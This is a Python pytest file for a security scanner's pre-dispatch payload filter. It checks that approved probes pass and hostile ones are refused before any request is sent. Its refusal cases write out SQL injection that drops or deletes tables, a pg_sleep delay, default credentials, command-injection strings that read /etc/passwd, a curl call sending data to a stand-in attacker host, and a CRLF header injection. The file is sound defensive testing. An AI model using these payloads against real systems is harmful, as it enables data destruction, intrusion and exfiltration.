"""Pre-dispatch payload safety tests (AGENTS.md §6, §14)."""

from __future__ import annotations

from typing import Any, cast

import pytest

from mirsad_worker.budget import ScanBudgetExhausted
from mirsad_worker.coverage import SkipReason
from mirsad_worker.egress import GuardedClient, GuardedResponse
from mirsad_worker.playbooks import (
    APPROVED_PAYLOADS,
    PLAYBOOK_PAYLOADS,
    PayloadLocation,
    PayloadRefused,
    RefusalReason,
    SafeRequester,
    UnsafePayload,
    evaluate_payload,
    require_safe_payload,
)
from mirsad_worker.playbooks.safety import assert_approved_playbook_payloads


class RecordingClient:
    def __init__(self) -> None:
        self.calls: list[dict[str, Any]] = []

    async def request(
        self,
        method: str,
        url: str,
        *,
        headers: dict[str, str] | None = None,
        content: str | bytes | None = None,
    ) -> GuardedResponse:
        self.calls.append(
            {"method": method, "url": url, "headers": headers, "content": content}
        )
        return GuardedResponse(
            status_code=200,
            headers=(("Content-Type", "text/plain"),),
            content=b"ok",
            url=url,
        )


def _requester(
    client: RecordingClient,
    *,
    refusals: list[str] | None = None,
    requests: list[int] | None = None,
    can_request: bool = True,
) -> SafeRequester:
    return SafeRequester(
        cast(GuardedClient, client),
        on_request=(lambda: requests.append(1)) if requests is not None else None,
        on_refusal=(lambda reason: refusals.append(reason.value)) if refusals is not None else None,
        can_request=(lambda: can_request) if can_request is not None else None,
        budget_reason=lambda: SkipReason.REQUEST_BUDGET_EXHAUSTED,
    )


def test_every_playbook_constant_is_approved() -> None:
    assert_approved_playbook_payloads(PLAYBOOK_PAYLOADS)
    for payload in APPROVED_PAYLOADS:
        decision = evaluate_payload(
            payload, method="GET", location=PayloadLocation.QUERY
        )
        assert decision.allowed is True


@pytest.mark.parametrize(
    ("payload", "reason"),
    [
        ("'; DROP TABLE users; --", RefusalReason.DESTRUCTIVE_SQL),
        ("'; TRUNCATE TABLE users; --", RefusalReason.DESTRUCTIVE_SQL),
        ("'; DELETE FROM users; --", RefusalReason.DESTRUCTIVE_SQL),
        ("'; SELECT pg_sleep(30); --", RefusalReason.DENIAL_OF_SERVICE),
        ("admin:admin", RefusalReason.CREDENTIAL_BRUTE_FORCE),
        ("rockyou wordlist", RefusalReason.CREDENTIAL_BRUTE_FORCE),
        ("; cat /etc/passwd", RefusalReason.REMOTE_CODE_EXECUTION),
        ("$(whoami)", RefusalReason.REMOTE_CODE_EXECUTION),
        ("bash -c 'id'", RefusalReason.REMOTE_CODE_EXECUTION),
        ("' UNION SELECT password FROM users --", RefusalReason.DATA_EXFILTRATION),
        ("curl https://evil.example.net/collect", RefusalReason.DATA_EXFILTRATION),
    ],
)
def test_destructive_payloads_are_refused_before_dispatch(
    payload: str, reason: RefusalReason
) -> None:
    decision = evaluate_payload(payload, method="GET", location=PayloadLocation.QUERY)
    assert decision.allowed is False
    assert decision.reason is reason


def test_unknown_payload_is_default_denied() -> None:
    decision = evaluate_payload(
        "hello world", method="GET", location=PayloadLocation.QUERY
    )
    assert decision.allowed is False
    assert decision.reason is RefusalReason.UNAPPROVED_PAYLOAD


@pytest.mark.parametrize(
    ("payload", "reason"),
    [
        ("", RefusalReason.INVALID_PAYLOAD),
        ("a" * 2_049, RefusalReason.PAYLOAD_TOO_LARGE),
        ("line\nbreak", RefusalReason.INVALID_PAYLOAD),
        (123, RefusalReason.INVALID_PAYLOAD),
    ],
)
def test_malformed_payloads_are_refused(payload: object, reason: RefusalReason) -> None:
    decision = evaluate_payload(payload, method="GET", location=PayloadLocation.QUERY)
    assert decision.allowed is False
    assert decision.reason is reason


def test_require_safe_payload_raises_with_reason() -> None:
    with pytest.raises(UnsafePayload) as raised:
        require_safe_payload(
            "'; DROP TABLE users; --",
            method="GET",
            location=PayloadLocation.QUERY,
        )
    assert raised.value.decision.reason is RefusalReason.DESTRUCTIVE_SQL


@pytest.mark.asyncio
async def test_safe_requester_refuses_url_payload_without_calling_client() -> None:
    client = RecordingClient()
    refusals: list[str] = []
    requester = _requester(client, refusals=refusals)

    with pytest.raises(PayloadRefused):
        await requester.request(
            "GET",
            "https://app.example.com/search?q=%27%3B+DROP+TABLE+users",
        )

    assert client.calls == []
    assert refusals == ["destructive_sql"]


@pytest.mark.asyncio
async def test_safe_requester_refuses_json_body_payload() -> None:
    client = RecordingClient()
    requester = _requester(client)

    with pytest.raises(PayloadRefused):
        await requester.request(
            "POST",
            "https://app.example.com/api/users",
            headers={"Content-Type": "application/json"},
            content='{"name": "\'; DROP TABLE users; --"}',
        )

    assert client.calls == []


@pytest.mark.asyncio
async def test_safe_requester_allows_approved_payload_and_records_request() -> None:
    client = RecordingClient()
    requests: list[int] = []
    requester = _requester(client, requests=requests)

    response = await requester.request(
        "GET",
        "https://app.example.com/search?q=%3Cmirsad-xss%3E",
        payloads=(("<mirsad-xss>", PayloadLocation.QUERY),),
    )

    assert response.status_code == 200
    assert len(client.calls) == 1
    assert requests == [1]


@pytest.mark.asyncio
async def test_safe_requester_stops_at_exhausted_budget() -> None:
    client = RecordingClient()
    requester = _requester(client, can_request=False)

    with pytest.raises(ScanBudgetExhausted):
        await requester.request("GET", "https://app.example.com/")

    assert client.calls == []


@pytest.mark.asyncio
async def test_safe_requester_rejects_header_injection() -> None:
    client = RecordingClient()
    requester = _requester(client)

    with pytest.raises(UnsafePayload):
        await requester.request(
            "GET",
            "https://app.example.com/",
            headers={"X-Test": "ok\r\nX-Evil: 1"},
        )

    assert client.calls == []
